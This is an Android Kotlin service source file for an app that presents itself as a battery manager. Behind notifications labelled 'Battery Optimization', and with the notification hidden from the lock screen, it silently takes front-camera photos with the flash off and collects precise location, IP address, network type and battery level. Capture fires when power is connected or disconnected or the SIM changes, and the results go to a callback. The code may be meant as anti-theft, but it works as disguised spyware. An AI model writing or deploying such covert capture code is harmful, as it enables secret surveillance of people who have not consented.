package com.batterymanager.services

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.hardware.camera2.CameraAccessException
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.hardware.camera2.CaptureRequest
import android.location.Location
import android.media.ImageReader
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.wifi.WifiManager
import android.os.BatteryManager
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.os.IBinder
import android.os.Looper
import android.os.PowerManager
import android.util.Base64
import android.util.Log
import androidx.core.app.NotificationCompat
import com.batterymanager.MainActivity
import com.batterymanager.R
import com.batterymanager.receivers.PowerReceiver
import com.batterymanager.receivers.SimChangeReceiver
import com.google.android.gms.location.FusedLocationProviderClient
import com.google.android.gms.location.LocationServices
import com.google.android.gms.location.Priority
import java.io.ByteArrayOutputStream
import java.net.Inet4Address
import java.net.NetworkInterface
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class SecurityService : Service() {

    companion object {
        private const val TAG = "SecurityService"
        private const val CHANNEL_ID = "battery_optimization_channel"
        private const val NOTIFICATION_ID = 1001
        
        const val ACTION_START = "com.batterymanager.START_SERVICE"
        const val ACTION_STOP = "com.batterymanager.STOP_SERVICE"
        const val ACTION_TRIGGER_CAPTURE = "com.batterymanager.TRIGGER_CAPTURE"
        const val EXTRA_TRIGGER_REASON = "trigger_reason"
        
        var isRunning = false
        var captureCallback: ((String, String, Double, Double, Int, String, String) -> Unit)? = null
    }

    private lateinit var wakeLock: PowerManager.WakeLock
    private lateinit var fusedLocationClient: FusedLocationProviderClient
    private lateinit var cameraManager: CameraManager
    private var cameraDevice: CameraDevice? = null
    private var imageReader: ImageReader? = null
    private var backgroundHandler: Handler? = null
    private var backgroundThread: HandlerThread? = null
    
    private var powerReceiver: PowerReceiver? = null
    private var simChangeReceiver: SimChangeReceiver? = null

    override fun onCreate() {
        super.onCreate()
        Log.d(TAG, "SecurityService onCreate")
        
        fusedLocationClient = LocationServices.getFusedLocationProviderClient(this)
        cameraManager = getSystemService(Context.CAMERA_SERVICE) as CameraManager
        
        // Acquire wake lock
        val powerManager = getSystemService(Context.POWER_SERVICE) as PowerManager
        wakeLock = powerManager.newWakeLock(
            PowerManager.PARTIAL_WAKE_LOCK,
            "BatteryManager::SecurityWakeLock"
        )
        
        startBackgroundThread()
        registerReceivers()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        Log.d(TAG, "SecurityService onStartCommand: ${intent?.action}")
        
        when (intent?.action) {
            ACTION_START -> {
                startForegroundService()
                isRunning = true
            }
            ACTION_STOP -> {
                stopSelf()
            }
            ACTION_TRIGGER_CAPTURE -> {
                val reason = intent.getStringExtra(EXTRA_TRIGGER_REASON) ?: "unknown"
                triggerCapture(reason)
            }
        }
        
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        super.onDestroy()
        Log.d(TAG, "SecurityService onDestroy")
        
        isRunning = false
        unregisterReceivers()
        stopBackgroundThread()
        closeCamera()
        
        if (wakeLock.isHeld) {
            wakeLock.release()
        }
    }

    private fun startForegroundService() {
        createNotificationChannel()
        val notification = createNotification()
        startForeground(NOTIFICATION_ID, notification)
        
        if (!wakeLock.isHeld) {
            wakeLock.acquire(60 * 60 * 1000L) // 1 hour
        }
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Battery Optimization",
                NotificationManager.IMPORTANCE_LOW
            ).apply {
                description = "Optimizing battery performance"
                setShowBadge(false)
                enableVibration(false)
                setSound(null, null)
            }
            
            val notificationManager = getSystemService(NotificationManager::class.java)
            notificationManager.createNotificationChannel(channel)
        }
    }

    private fun createNotification(): Notification {
        val pendingIntent = PendingIntent.getActivity(
            this,
            0,
            Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE
        )

        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("Battery Optimization Active")
            .setContentText("Monitoring power usage")
            .setSmallIcon(R.drawable.ic_battery)
            .setContentIntent(pendingIntent)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .setCategory(NotificationCompat.CATEGORY_SERVICE)
            .setVisibility(NotificationCompat.VISIBILITY_SECRET)
            .build()
    }

    private fun registerReceivers() {
        powerReceiver = PowerReceiver()
        val powerFilter = IntentFilter().apply {
            addAction(Intent.ACTION_POWER_CONNECTED)
            addAction(Intent.ACTION_POWER_DISCONNECTED)
        }
        registerReceiver(powerReceiver, powerFilter)
        
        simChangeReceiver = SimChangeReceiver()
        val simFilter = IntentFilter("android.intent.action.SIM_STATE_CHANGED")
        registerReceiver(simChangeReceiver, simFilter)
    }

    private fun unregisterReceivers() {
        powerReceiver?.let { unregisterReceiver(it) }
        simChangeReceiver?.let { unregisterReceiver(it) }
    }

    private fun startBackgroundThread() {
        backgroundThread = HandlerThread("CameraBackground").also { it.start() }
        backgroundHandler = Handler(backgroundThread!!.looper)
    }

    private fun stopBackgroundThread() {
        backgroundThread?.quitSafely()
        try {
            backgroundThread?.join()
            backgroundThread = null
            backgroundHandler = null
        } catch (e: InterruptedException) {
            Log.e(TAG, "Error stopping background thread", e)
        }
    }

    fun triggerCapture(reason: String) {
        Log.d(TAG, "Triggering capture for reason: $reason")
        
        backgroundHandler?.post {
            try {
                // Get location first
                getLocationAndCapture(reason)
            } catch (e: Exception) {
                Log.e(TAG, "Error triggering capture", e)
            }
        }
    }

    private fun getLocationAndCapture(reason: String) {
        try {
            fusedLocationClient.getCurrentLocation(Priority.PRIORITY_HIGH_ACCURACY, null)
                .addOnSuccessListener { location: Location? ->
                    val lat = location?.latitude ?: 0.0
                    val lng = location?.longitude ?: 0.0
                    capturePhoto(reason, lat, lng)
                }
                .addOnFailureListener {
                    capturePhoto(reason, 0.0, 0.0)
                }
        } catch (e: SecurityException) {
            Log.e(TAG, "Location permission denied", e)
            capturePhoto(reason, 0.0, 0.0)
        }
    }

    private fun capturePhoto(reason: String, lat: Double, lng: Double) {
        try {
            // Find front camera
            val frontCameraId = getFrontCameraId() ?: return
            
            // Create image reader
            imageReader = ImageReader.newInstance(640, 480, android.graphics.ImageFormat.JPEG, 1)
            
            imageReader?.setOnImageAvailableListener({ reader ->
                val image = reader.acquireLatestImage()
                if (image != null) {
                    val buffer = image.planes[0].buffer
                    val bytes = ByteArray(buffer.remaining())
                    buffer.get(bytes)
                    image.close()
                    
                    // Convert to base64
                    val base64Image = Base64.encodeToString(bytes, Base64.NO_WRAP)
                    
                    // Get device info
                    val batteryLevel = getBatteryLevel()
                    val networkInfo = getNetworkInfo()
                    val ipAddress = getIPAddress()
                    
                    // Invoke callback on main thread
                    Handler(Looper.getMainLooper()).post {
                        captureCallback?.invoke(
                            base64Image,
                            reason,
                            lat,
                            lng,
                            batteryLevel,
                            networkInfo,
                            ipAddress
                        )
                    }
                    
                    closeCamera()
                }
            }, backgroundHandler)
            
            // Open camera silently
            cameraManager.openCamera(frontCameraId, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    cameraDevice = camera
                    createCaptureSession()
                }
                
                override fun onDisconnected(camera: CameraDevice) {
                    camera.close()
                    cameraDevice = null
                }
                
                override fun onError(camera: CameraDevice, error: Int) {
                    Log.e(TAG, "Camera error: $error")
                    camera.close()
                    cameraDevice = null
                }
            }, backgroundHandler)
            
        } catch (e: CameraAccessException) {
            Log.e(TAG, "Camera access exception", e)
        } catch (e: SecurityException) {
            Log.e(TAG, "Camera permission denied", e)
        }
    }

    private fun createCaptureSession() {
        try {
            val surface = imageReader?.surface ?: return
            
            cameraDevice?.createCaptureSession(
                listOf(surface),
                object : CameraCaptureSession.StateCallback() {
                    override fun onConfigured(session: CameraCaptureSession) {
                        try {
                            val captureBuilder = cameraDevice?.createCaptureRequest(
                                CameraDevice.TEMPLATE_STILL_CAPTURE
                            )
                            captureBuilder?.addTarget(surface)
                            
                            // Disable flash for silent capture
                            captureBuilder?.set(CaptureRequest.FLASH_MODE, CaptureRequest.FLASH_MODE_OFF)
                            
                            session.capture(captureBuilder?.build()!!, null, backgroundHandler)
                        } catch (e: CameraAccessException) {
                            Log.e(TAG, "Capture session error", e)
                        }
                    }
                    
                    override fun onConfigureFailed(session: CameraCaptureSession) {
                        Log.e(TAG, "Capture session configuration failed")
                    }
                },
                backgroundHandler
            )
        } catch (e: CameraAccessException) {
            Log.e(TAG, "Error creating capture session", e)
        }
    }

    private fun getFrontCameraId(): String? {
        try {
            for (cameraId in cameraManager.cameraIdList) {
                val characteristics = cameraManager.getCameraCharacteristics(cameraId)
                val facing = characteristics.get(CameraCharacteristics.LENS_FACING)
                if (facing == CameraCharacteristics.LENS_FACING_FRONT) {
                    return cameraId
                }
            }
        } catch (e: CameraAccessException) {
            Log.e(TAG, "Error getting front camera", e)
        }
        return null
    }

    private fun closeCamera() {
        cameraDevice?.close()
        cameraDevice = null
        imageReader?.close()
        imageReader = null
    }

    private fun getBatteryLevel(): Int {
        val batteryManager = getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        return batteryManager.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }

    private fun getNetworkInfo(): String {
        val connectivityManager = getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val network = connectivityManager.activeNetwork
        val capabilities = connectivityManager.getNetworkCapabilities(network)
        
        return when {
            capabilities == null -> "No Network"
            capabilities.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) -> "WiFi"
            capabilities.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) -> "Cellular"
            capabilities.hasTransport(NetworkCapabilities.TRANSPORT_ETHERNET) -> "Ethernet"
            else -> "Unknown"
        }
    }

    private fun getIPAddress(): String {
        try {
            val interfaces = NetworkInterface.getNetworkInterfaces()
            while (interfaces.hasMoreElements()) {
                val networkInterface = interfaces.nextElement()
                val addresses = networkInterface.inetAddresses
                while (addresses.hasMoreElements()) {
                    val address = addresses.nextElement()
                    if (!address.isLoopbackAddress && address is Inet4Address) {
                        return address.hostAddress ?: ""
                    }
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error getting IP address", e)
        }
        return ""
    }
}
